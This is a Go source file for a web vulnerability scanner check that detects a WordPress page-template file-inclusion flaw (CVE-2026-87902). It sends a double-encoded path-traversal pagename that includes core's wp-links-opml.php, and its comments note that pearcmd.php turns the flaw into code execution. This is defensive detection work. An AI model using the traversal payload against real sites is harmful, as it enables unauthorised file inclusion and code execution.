package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WordPressTemplate{}) }

const ruleWPTemplate = "app.wordpress.cve-2026-87902"

// wpTemplateTraversal is pagename for page-templates/../../../../wp-links-opml,
// encoded twice: WordPress's slug sanitizer keeps %2f and %2e, and
// get_page_template() decodes them. From the theme's directory
// (wp-content/themes/<theme>/), page-templates/.. and three more climbs
// reach the site's root.
const wpTemplateTraversal = "templates%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fwp-links-opml"

// WordPressTemplate checks WordPress core for CVE-2026-87902 (4.7.0 up to
// 7.1.2 and the matching security releases): get_page_template() builds
// page-{pagename}.php from the request's pagename, decoded, so a pagename
// that continues a theme directory starting with page- (Twenty Twelve's
// page-templates, and many themes') and climbs out includes any PHP file
// the server can read, without credentials; with PEAR's pearcmd.php on the
// server that runs code. Exploited within hours of the fix.
//
// On each WordPress install the pages show, it finds a published page
// (the REST API's pages) and asks for it with a pagename climbing from
// page-templates to core's own wp-links-opml.php: the site's OPML (links
// list) answered on a page's URL is the finding. That file only prints
// the links; nothing else runs.
type WordPressTemplate struct{}

func (WordPressTemplate) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress-template",
		Name: "WordPress page template file inclusion (CVE-2026-87902)",
		Description: "On WordPress, asks for a page with a pagename climbing from the theme's page-templates directory to core's " +
			"wp-links-opml.php: its OPML on the page's URL means anyone includes the site's PHP files. Nothing else runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "wordpress", "lfi"},
		Rules:         []string{ruleWPTemplate},
	}
}

func (WordPressTemplate) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		pages, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{RawQuery: "rest_route=/wp/v2/pages&per_page=1&_fields=id"}).String())
		if err != nil || pages.Response.StatusCode != http.StatusOK {
			continue
		}
		var ps []struct {
			ID int `json:"id"`
		}
		if json.Unmarshal(pages.Body, &ps) != nil || len(ps) == 0 || ps[0].ID == 0 {
			continue
		}
		u := *base
		u.RawQuery = fmt.Sprintf("page_id=%d&pagename=%s", ps[0].ID, wpTemplateTraversal)
		ex, err := env.HTTP.Get(ctx, u.String())
		if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("<opml")) ||
			!strings.Contains(ex.Response.Header.Get("Content-Type"), "xml") {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = "pagename=" + wpTemplateTraversal
		ev.Highlight = "<opml"
		ev.Data = map[string]string{"page_id": fmt.Sprint(ps[0].ID), "shown": "a page's URL answered with the site's OPML: " +
			"get_page_template() climbed out of the theme's page-templates directory and included core's wp-links-opml.php"}
		env.Emit(finding.Finding{RuleID: ruleWPTemplate, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u.String(), Method: http.MethodGet, Parameter: "pagename", ParameterIn: "query"}, Evidence: ev})
	}
	return nil
}
